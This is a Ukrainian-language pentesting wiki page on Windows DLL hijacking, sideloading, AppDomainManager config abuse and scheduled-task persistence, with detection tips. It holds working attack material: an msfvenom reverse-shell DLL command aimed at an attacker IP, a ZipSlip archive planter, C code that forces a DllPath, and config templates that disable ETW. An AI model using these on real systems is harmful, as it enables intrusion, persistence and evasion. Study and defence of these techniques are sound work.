# <span class="translation-source-anchor" id="dll-hijacking"></span>Перехоплення DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Перехоплення DLL полягає в тому, щоб змусити довірений застосунок завантажити шкідливу DLL. Цей термін охоплює кілька тактик, зокрема **підміну DLL, ін’єкцію та побічне завантаження DLL**. Його переважно використовують для виконання коду та закріплення в системі, а рідше — для підвищення привілеїв. Хоча тут увагу зосереджено на підвищенні привілеїв, спосіб перехоплення залишається однаковим незалежно від мети.

### <span class="translation-source-anchor" id="common-techniques"></span>Поширені методи

Для перехоплення DLL застосовують кілька методів, ефективність кожного з яких залежить від того, як застосунок завантажує DLL:<sup>[[4]](#references)</sup>

1. **Заміна DLL**: заміна справжньої DLL шкідливою, за потреби з використанням проксіювання DLL для збереження функціональності оригінальної DLL.
2. **Перехоплення порядку пошуку DLL**: розміщення шкідливої DLL у шляху пошуку перед легітимною, використовуючи порядок пошуку застосунку.
3. **Перехоплення фантомної DLL**: створення шкідливої DLL, яку застосунок завантажить, вважаючи її необхідною DLL, що насправді не існує.
4. **Перенаправлення DLL**: зміна параметрів пошуку, як-от `%PATH%` або файлів `.exe.manifest` / `.exe.local`, щоб спрямувати застосунок до шкідливої DLL.
5. **Заміна DLL у WinSxS**: підміна легітимної DLL шкідливим аналогом у каталозі WinSxS — метод, який часто пов’язують із побічним завантаженням DLL.
6. **Перехоплення DLL через відносний шлях**: розміщення шкідливої DLL у каталозі, контрольованому користувачем, разом із копією застосунку; цей метод нагадує техніки виконання через проксі-бінарний файл.

Застосунок також може реалізувати **власний завантажувач DLL**. Привілейований процес може перебирати файли в дочірньому каталозі, наприклад `Libraries` або `Plugins`, і передавати вибрану DLL допоміжному компоненту незалежно від звичайного порядку пошуку DLL у Windows. Якщо інший обліковий запис може створювати файли саме в цьому каталозі, це привід для перевірки: з’ясуйте, від чийого імені працює процес, які дозволи фактично надає ACL каталогу, за яким правилом вибирається файл і чи можна запустити операцію завантаження. Можливість запису в каталог поруч із виконуваним файлом сама собою не доводить, що процес завантажує з нього DLL.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Додавання імпортів до PE після встановлення

За класичного побічного завантаження довірений PE-файл залишається незмінним, а атака спирається на визначення шляху до DLL за її назвою. **Додавання імпортів** натомість змінює PE-файл, який уже завантажує довірена програма. Зловмисник додає дескриптор імпорту та пов’язані записи таблиць пошуку й IAT для контрольованої ним DLL. Коли Windows рекурсивно розв’язує цю залежність, вона відображає додану DLL у пам’ять і запускає її код ініціалізації всередині загалом легітимного процесу. Це зміна PE-файлу на диску, а не заміна вказівника на функцію в IAT процесу, що працює, за допомогою runtime-хука.<sup>[[31]](#references)[[32]](#references)</sup>

Зміненим PE-файлом може бути проміжна DLL постачальника, а не виконуваний файл, який запускає користувач або Планувальник завдань. Типова послідовність дій:<sup>[[32]](#references)</sup>

1. Скопіювати легітимний виконуваний файл і його залежності до каталогу, контрольованого зловмисником.
2. Змінити структури імпорту однієї із залежностей так, щоб вони посилалися на шкідливу DLL, зберігши очікувані експорти цієї залежності та її звичайну поведінку.
3. Налаштувати автозапуск або заплановане завдання для запуску легітимного виконуваного файлу. Завантажувач відобразить у пам’ять змінену залежність, а потім нову імпортовану DLL. Відомості про перелік завдань див. у розділі [Підвищення привілеїв за допомогою автозапуску](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Не виконувати ресурсоємні операції в `DllMain`; у дослідженому випадку завантажувач створював робочий потік і продовжував у ньому поетапне розшифрування.

Цей випадок відрізняється від компрометації ланцюга постачання на боці постачальника, якщо його пакет не змінено, а модифікацію іморту виконано після встановлення. Перевіряйте кожен модуль у каталозі з підготовленими файлами, а не лише основний EXE: порівнюйте списки імпортів і хеші залежностей із завідомо справною інсталяцією, перевіряйте підписи та досліджуйте запуск бінарних файлів постачальника з неочікуваних доступних для запису місць, як-от `C:\ProgramData`. Заплановане завдання, що вказує на копію утиліти для звітів про збої або оновлення в такому каталозі, є особливо корисною відправною точкою для розслідування.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Перехоплення AppDomainManager (`<exe>.config` + збірка зловмисника)

Класичне побічне завантаження DLL — не єдиний спосіб змусити довірений процес **.NET Framework** завантажити код зловмисника. Якщо цільовий виконуваний файл є **керованим** застосунком, CLR також звертається до **файлу конфігурації застосунку**, названого за виконуваним файлом (наприклад, `Setup.exe.config`). У цьому файлі можна визначити власний **AppDomainManager**. Якщо конфігурація вказує на збірку, контрольовану зловмисником і розміщену поруч з EXE, CLR завантажує її **до переходу на звичайний шлях виконання коду застосунку**, і її код виконується всередині довіреного процесу.<sup>[[24]](#references)</sup>

Згідно зі схемою конфігурації .NET Framework від Microsoft, для використання власного менеджера мають бути присутні і `<appDomainManagerAssembly>`, і `<appDomainManagerType>`.<sup>[[16]](#references)[[17]](#references)</sup>

Мінімальна конфігурація:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Мінімальний менеджер:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Практичні примітки:
- Ця техніка **специфічна для .NET Framework**. Вона залежить від обробки конфігурації CLR, а не від порядку пошуку DLL у Win32.
- Хост має бути саме **керованим EXE-файлом**. Швидка перевірка: `sigcheck -m target.exe`, `corflags target.exe` або пошук **CLR Runtime Header** у метаданих PE.
- Назва конфігураційного файлу має точно відповідати назві виконуваного файлу (`<binary>.config`), а сам файл зазвичай розташований **поруч з EXE-файлом**.
- Це корисно для **підписаних бінарних файлів Microsoft або інших постачальників**, оскільки довірений EXE-файл залишається незмінним, тоді як зловмисна керована збірка виконується в його процесі.
- Якщо у вас уже є каталог інсталятора чи оновлення з правом запису, перехоплення AppDomainManager можна використати як **перший етап**, а на наступних етапах застосувати класичне завантаження DLL через sideloading або рефлективне завантаження.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Підписаний тип AppDomainManager як засіб використання конфігураційного файлу

Звичайне перехоплення конфігурації AppDomainManager, описане вище, вказує на збірку зловмисника. Інший шлях у .NET Framework використовує **підписану збірку**, розміщену поруч із хостом або доступну для завантаження іншим способом, тип менеджера якої зчитує контрольовані зловмисником супровідні дані. Зловмисникові все одно потрібен контроль над файлом `.exe.config` поруч із керованим хостом і над додатковими файлами; підпис вибраної збірки не робить безпечними її конфігураційні дані. Механізм конфігурації є штатною поведінкою AppDomainManager, а наведений нижче ланцюжок із використанням підписаного типу спостерігали під час аналізу NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

У цьому ланцюжку конфігурація вибирає `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` зі збірки `Microsoft.HostIntegration.Connectors`. Під час ініціалізації цей тип шукає `fabric.config` у каталозі застосунку. Запис `customType` задає `System.Resources.ResXResourceSet` і передає `Resources.resx` як аргумент його конструктора, унаслідок чого викликається парсер ресурсів без потреби розміщувати створену зловмисником DLL із менеджером. Для цього на цільовій системі мають бути доступні пов’язана з AppFabric підписана збірка та названі класи фреймворку; це не універсальна властивість будь-якого керованого EXE-файлу.<sup>[[35]](#references)</sup> Налаштований AppDomainManager також потребує застосунку з повним рівнем довіри; інакше CLR викидає виняток `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Вміст `Resources.resx` є точкою небезпечної десеріалізації, а не просто файлом даних; див. [RESX до BinaryFormatter і XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). На описаному етапі завантажувач XAML також отримував свій ключ AES із хешу SHA-256 **повного командного рядка хоста, переведеного в нижній регістр** і використовував перші 16 байтів декодованого блоба як IV. Тому повторний запуск цих файлів з іншим командним рядком призводить до помилки розшифрування ще до завантаження наступного XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager як завантажувач і засіб початкового налаштування запланованого завдання

Практичний сценарій проникнення полягає в поєднанні довіреного керованого EXE зі шкідливим `*.config` і шкідливою DLL AppDomainManager, яка слугує лише **невеликим завантажувачем початкового етапу**:<sup>[[25]](#references)</sup>

1. Користувач запускає підписаний інсталятор або засіб оновлення .NET із правдоподібного розташування, наприклад `%USERPROFILE%\Downloads`.
2. Розташований поруч файл конфігурації змушує CLR завантажити збірку зловмисника **до** початку виконання логіки легітимного застосунку.
3. Шкідливий менеджер виконує **перевірку шляху** (наприклад, продовжує роботу, лише якщо EXE хоста запущено з `Downloads`, і дозволяє запуск другого етапу лише з `%LOCALAPPDATA%`).
4. Якщо перевірку пройдено, він завантажує справжній payload у шлях, доступний користувачеві для запису, наприклад `%LOCALAPPDATA%\PerfWatson2.exe`, і забезпечує закріплення за допомогою запланованого завдання.

Чому цей варіант важливий:
- Підписаний EXE хоста залишається незмінним, тому під час аналізу, що обмежується хешуванням основного бінарного файлу, компрометацію можна не помітити.
- Прості методи **протидії аналізу на основі шляху** трапляються часто: переміщення трійки ZIP/EXE/DLL на робочий стіл, у Temp або в шлях пісочниці може навмисно порушити ланцюжок.
- DLL AppDomainManager першого етапу може залишатися невеликою й малопомітною, тоді як справжній імплант завантажується пізніше.

Мінімальний приклад закріплення, який часто трапляється в цьому сценарії:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Примітки:
- ` /rl highest` означає **найвищий доступний рівень** для цього користувача/сеансу; сам собою цей параметр не гарантує підвищення привілеїв до рівня SYSTEM.
- Цю техніку часто доречніше класифікувати як **виконання/закріплення через зловживання конфігурацією .NET**, а не як класичне перехоплення DLL через порядок пошуку відсутньої DLL, хоча зловмисники часто поєднують обидва підходи.

Орієнтири для виявлення:
- Підписані виконувані файли .NET, запущені з **каталогів розпакування ZIP-архівів**, `Downloads`, `%TEMP%` або інших каталогів, доступних користувачеві для запису, із **розміщеним поруч** файлом `<exe>.config`.
- Нові заплановані завдання, дія яких вказує на `%LOCALAPPDATA%`, `%APPDATA%` або `Downloads`, а назви імітують засоби оновлення браузерів чи постачальників ПЗ.
- Короткоживучі процеси-завантажувачі .NET, які відразу завантажують інший EXE, а потім запускають `schtasks.exe`.
- Зразки, які передчасно завершують роботу, якщо шлях до виконуваного файлу не відповідає очікуваному каталогу профілю користувача.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Перехоплення наявного запланованого завдання для повторного запуску ланцюжка sideloading

Для закріплення шукайте не лише випадки **створення нового завдання**. Деякі зловмисні групи чекають, доки легітимний інсталятор створить **звичайне завдання оновлення**, а потім **переписують дію завдання**, щоб його наявні назва, автор і тригер залишалися звичними для фахівців із захисту.

Робоча послідовність, яку можна використовувати повторно:
1. Установіть/запустіть легітимне ПЗ та визначте завдання, яке воно зазвичай створює.
2. Експортуйте XML завдання та запишіть поточні значення `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Замініть лише дію, щоб завдання запускало ваш **довірений хостовий EXE** з проміжного каталогу, доступного користувачеві для запису, після чого він завантажить справжній payload через sideloading або AppDomain.
4. Повторно зареєструйте завдання під тією самою назвою замість створення нового, очевидного артефакту закріплення.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Чому це менш помітно:
- Назва завдання все ще може виглядати легітимною (наприклад, як засіб оновлення постачальника).
- Його запускає **служба планувальника завдань**, тому перевірка батьківського процесу та процесів-предків часто показує очікуваний ланцюжок планувальника замість `explorer.exe`.
- Команди DFIR, які шукають лише **нові назви завдань**, можуть пропустити завдання, яке вже було зареєстроване, але дія якого тепер вказує на `%LOCALAPPDATA%`, `%APPDATA%` або інший шлях під контролем зловмисника.

Швидкі орієнтири для пошуку:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Порівнюйте XML-файли `C:\Windows\System32\Tasks\*` і метадані `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` з базовим станом.
- Налаштуйте сповіщення, коли **завдання оновлення, що виглядає як завдання постачальника**, виконує файл із **каталогів, доступних для запису користувачеві**, або запускає .NET EXE, поряд із яким розміщено файл `*.config`.

> [!TIP]
> Щоб ознайомитися з покроковим ланцюжком, який поєднує HTML-стейджинг, конфігурації AES-CTR та .NET-імпланти із сайдлоадингом DLL, перегляньте наведений нижче робочий процес.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Прив’язування стадії, завантаженої через сайдлоадинг, до командного рядка служби

DLL, завантажена через сайдлоадинг, може вимагати не лише очікуваних імен хостового EXE-файлу та DLL. Mandiant описала завантажувач, який прив’язує розшифрування пейлоада до аргументу командного рядка й імені свого хостового виконуваного файлу.<sup>[[33]](#references)</sup> У пізнішому ланцюжку на основі служби копія легітимного хостового файлу завантажувала розміщену поруч `mscoree.dll`, яка експортувала `LockClrVersion` і розшифровувала вбудовану стадію лише після отримання ключа AES-128 з аргументу служби та базового імені хостового виконуваного файлу. Кожне вхідне значення обрізалося або доповнювалося NUL-байтами до 16 байтів; ключ обчислювався побайтово як `argument XOR embedded_key XOR executable_basename`, після чого пейлоад розшифровувався за допомогою AES-CBC без доповнення. Перейменування хостового файлу або його запуск без очікуваного аргументу змінює ключ і не дає розшифрувати цю стадію, навіть якщо DLL завантажується. Під час відтворення або аналізу цього варіанта зберігайте точні аргумент командного рядка та базове ім’я файлу.<sup>[[34]](#references)</sup>

Це **перевірка перед запуском пейлоада, накладена на звичайний сайдлоадинг DLL**, а не нове правило порядку пошуку DLL чи самостійний механізм підвищення привілеїв. Контекст безпеки служби визначає отриманий рівень привілеїв. [Робочий процес C2 через GitHub issue та файл репозиторію](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) окремо описує подальший транспорт.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Пошук відсутніх DLL

Найпоширеніший спосіб знайти відсутні DLL у системі — запустити [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) від sysinternals, **установивши** **такі 2 фільтри**:

![Поширені методи — пошук відсутніх DLL: найпоширеніший спосіб знайти відсутні DLL у системі — запустити procmon від sysinternals, установивши такі 2 фільтри](<../../../images/image (961).png>)

![Поширені методи — пошук відсутніх DLL: найпоширеніший спосіб знайти відсутні DLL у системі — запустити procmon від sysinternals, установивши такі 2 фільтри](<../../../images/image (230).png>)

і відображати лише **активність файлової системи**:

![Поширені методи — пошук відсутніх DLL: відображайте лише активність файлової системи](<../../../images/image (153).png>)

Якщо ви шукаєте **відсутні DLL загалом**, **залиште** програму запущеною на **кілька секунд**.\
Якщо ви шукаєте **відсутню DLL у конкретному виконуваному файлі**, установіть ще один фільтр, наприклад **"Process Name" "contains" `<exec name>`**, запустіть цей файл і зупиніть захоплення подій.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Експлуатація відсутніх DLL

Для підвищення привілеїв шукайте **DLL, яку привілейований процес намагається завантажити** з розташування, доступного вам для запису. Це можливо, коли ви контролюєте каталог, який перевіряється раніше за каталог із легітимною DLL, або коли запитуваної DLL не існує і ви можете записати файл до одного з каталогів, у яких ведеться пошук.

### <span class="translation-source-anchor" id="dll-search-order"></span>Порядок пошуку DLL

**У** [**документації Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **можна знайти докладний опис того, як завантажуються DLL.**

**Програми Windows** шукають DLL за набором **заздалегідь визначених шляхів пошуку** в певній послідовності. Проблема DLL hijacking виникає, коли шкідливу DLL розміщують в одному з цих каталогів так, щоб вона завантажилася раніше за справжню DLL. Щоб запобігти цьому, слід забезпечити використання програмою абсолютних шляхів під час звернення до потрібних їй DLL.

Нижче наведено **порядок пошуку DLL у 32-бітних** системах:

1. Каталог, з якого завантажено програму.
2. Системний каталог. Щоб отримати шлях до нього, скористайтеся функцією [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya).(_C:\Windows\System32_)
3. 16-бітний системний каталог. Функції для отримання шляху до нього немає, але пошук у ньому виконується. (_C:\Windows\System_)
4. Каталог Windows. Щоб отримати шлях до нього, скористайтеся функцією [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya).
   1. (_C:\Windows_)
5. Поточний каталог.
6. Каталоги, перелічені в змінній середовища PATH. Зверніть увагу, що сюди не входить шлях для окремої програми, заданий ключем реєстру **App Paths**. Ключ **App Paths** не використовується під час визначення шляху пошуку DLL.

Це **стандартний** порядок пошуку, коли ввімкнено **SafeDllSearchMode**. Якщо його вимкнути, поточний каталог переміститься на друге місце. Щоб вимкнути цю функцію, створіть значення реєстру **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** і встановіть для нього 0 (за замовчуванням функцію ввімкнено).

Якщо функцію [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) викликано з **LOAD_WITH_ALTERED_SEARCH_PATH**, пошук починається в каталозі виконуваного модуля, який завантажує **LoadLibraryEx**.

Зрештою, DLL можна завантажити за абсолютним шляхом, а не за іменем. У такому разі Windows шукає саму DLL лише за цим шляхом; залежності, запитувані за іменем, і далі шукаються у відповідному порядку.

Є й інші способи змінити порядок пошуку, але тут я їх не пояснюватиму.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Поєднання довільного запису файлу з перехопленням відсутньої DLL

**Пов’язаний метод:** [перемикання точки монтування, кероване oplock, під час привілейованого виправлення](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Використовуйте фільтри **ProcMon** (`Process Name` = цільовий EXE, `Path` закінчується на `.dll`, `Result` = `NAME NOT FOUND`), щоб зібрати імена DLL, які процес шукає, але не знаходить.<sup>[[14]](#references)</sup>
2. Якщо бінарний файл запускається **за розкладом або як служба**, DLL з одним із цих імен, розміщена в **каталозі програми** (позиція №1 у порядку пошуку), завантажиться під час наступного запуску. В одному випадку зі сканером .NET процес шукав `hostfxr.dll` у `C:\samples\app\`, перш ніж завантажити справжню копію з `C:\Program Files\dotnet\fxr\...`.
3. Створіть DLL із пейлоадом (наприклад, reverse shell) з будь-яким експортом: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Якщо доступний вам примітив — **довільний запис у стилі ZipSlip**, створіть ZIP-архів, запис якого виходить за межі каталогу розпакування, щоб DLL опинилася в каталозі програми:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Доставте архів до папки вхідних повідомлень або спільного ресурсу, за яким ведеться спостереження; коли заплановане завдання повторно запустить процес, він завантажить шкідливу DLL і виконає ваш код від імені облікового запису служби.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Розміщення в каталозі підвантаження DLL через конфігурацію

Віддалено отримана **конфігурація ресурсів**, а не лише маніфест оновлення виконуваного файлу, може визначати, куди клієнт зберігає завантажені файли. У вразливих випусках Sogou Input Method для Windows до версії 16.10 команда `SGTool.exe --appid=scdreg -update` отримувала через HTTP конфігурацію значків фірмових словників. Відповідь використовувала AES-256-CBC із ключем та IV, вбудованими в `SGTool.exe`, тому шифрування не забезпечувало автентифікації сервера. Зловмисник, який контролював розв’язання DNS або HTTP-відповідь, міг надати замінну зашифровану конфігурацію. Її URL-адреси завантаження, відповідні значення `md5` і поля призначення `icon` можна було змінити разом; контрольна сума перевіряла вибрані зловмисником файли, а не їхнє походження від постачальника.<sup>[[36]](#references)</sup>

Простежте ланцюжок **поле конфігурації → збережений файл → умова запуску**. У цьому випадку підроблені записи значків зберігали підписаний виконуваний файл як `\SogouInput\Components\SogouComMgr.exe`, а DLL — як `\SogouInput\Components\libcef.dll`. Подальше встановлення або завантаження компонента запускало підмінений менеджер, який завантажував DLL із того самого каталогу. Як альтернативний шлях, легітимний менеджер під час обробки `-invoke BizCenterComBundle BizCenterCom` міг запустити підготовлений допоміжний виконуваний файл із каталогу версії `\Components\biz_center\<version_number>\`; після цього допоміжний файл підвантажував DLL із сусіднього каталогу. Ці шляхи не можна використовувати одночасно: перший замінює менеджер, потрібний для другого. Обидва можуть порушити роботу застосунку, а нова версія компонента може обійти підготовлений каталог версії. Код виконується в контексті компонента, а не обов’язково з підвищеними привілеями. Про пов’язану межу довіри для неавтентифікованих метаданих і контрольних сум див. [перехоплення механізму автоматичного оновлення](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Примусове підвантаження DLL через RTL_USER_PROCESS_PARAMETERS.DllPath

Один із просунутих способів передбачувано вплинути на шлях пошуку DLL новоствореного процесу — задати поле DllPath у RTL_USER_PROCESS_PARAMETERS під час створення процесу за допомогою нативних API ntdll. Якщо вказати тут каталог, контрольований зловмисником, цільовий процес, який шукає імпортовану DLL за назвою (без абсолютного шляху й без використання прапорців безпечного завантаження), можна змусити завантажити шкідливу DLL із цього каталогу.

Ключова ідея
- Сформуйте параметри процесу за допомогою RtlCreateProcessParametersEx і вкажіть власне значення DllPath, що веде до контрольованої вами папки (наприклад, каталогу, де міститься ваш дропер або розпаковувач).
- Створіть процес за допомогою RtlCreateUserProcess. Коли цільовий виконуваний файл шукатиме DLL за назвою, завантажувач врахує вказаний DllPath, що дасть змогу надійно підвантажити DLL, навіть якщо шкідлива DLL розташована не в одному каталозі з цільовим EXE.

Примітки та обмеження
- Це впливає на дочірній процес, що створюється; на відміну від цього, SetDllDirectory впливає лише на поточний процес.
- Цільовий процес має імпортувати DLL або викликати LoadLibrary для DLL за назвою (без абсолютного шляху й без використання LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Перехопити KnownDLLs і жорстко задані абсолютні шляхи не вдасться. Перенаправлені експорти й SxS можуть змінювати пріоритет пошуку.

Мінімальний приклад на C (ntdll, рядки широких символів, спрощена обробка помилок):

<details>
<summary>Повний приклад на C: примусове підвантаження DLL через RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Приклад практичного використання
- Помістіть шкідливу xmllite.dll (яка експортує потрібні функції або перенаправляє виклики до справжньої бібліотеки) у свій каталог DllPath.
- Запустіть підписаний виконуваний файл, який, як відомо, шукає xmllite.dll за назвою, використовуючи описану вище техніку. Завантажувач знаходить імпортовану бібліотеку через заданий DllPath і завантажує вашу DLL.

Цю техніку спостерігали в реальних атаках для створення багатоступеневих ланцюжків sideloading: початковий завантажувач розміщує допоміжну DLL, яка потім запускає підписаний Microsoft виконуваний файл, вразливий до hijacking, із власним DllPath, щоб примусово завантажити DLL зловмисника з проміжного каталогу.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Перехоплення AppDomainManager у .NET через `.exe.config`

Для цілей на **.NET Framework** sideloading можна виконати **до `Main()`**, не змінюючи пам’ять, через розташований поруч із застосунком файл **`.exe.config`**. Замість того щоб покладатися лише на порядок пошуку DLL у Win32, зловмисник розміщує легітимний .NET EXE поруч зі шкідливим конфігураційним файлом і однією чи кількома збірками під своїм контролем.

Як працює цей ланцюжок:<sup>[[15]](#references)[[22]](#references)</sup>
1. Запускається виконуваний файл хоста, і **CLR зчитує `<exe>.config`**.
2. Конфігураційний файл задає **`<appDomainManagerAssembly>`** і **`<appDomainManagerType>`**, щоб середовище виконання створило екземпляр `AppDomainManager` під контролем зловмисника.
3. Шкідливий менеджер отримує **можливість виконати код до `Main()`** у процесі довіреного хоста.
4. Той самий конфігураційний файл може змусити CLR спочатку шукати локальні збірки (наприклад, `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) і послабити перевірки середовища виконання та телеметрію без безпосередньої зміни коду в пам’яті.

Типовий для кампаній шаблон (точна вкладеність може відрізнятися залежно від директиви / версії CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Чому це корисно:
- **`<probing privatePath="."/>`** обмежує пошук збірок каталогом застосунку, перетворюючи його на передбачуване місце для sideloading.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** передають виконання коду зловмисника під час ініціалізації CLR, ще до запуску логіки легітимного застосунку.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** може дозволити застосунку з повним рівнем довіри завантажувати непідписані або змінені збірки без помилки перевірки строгого імені.<sup>[[19]](#references)</sup>
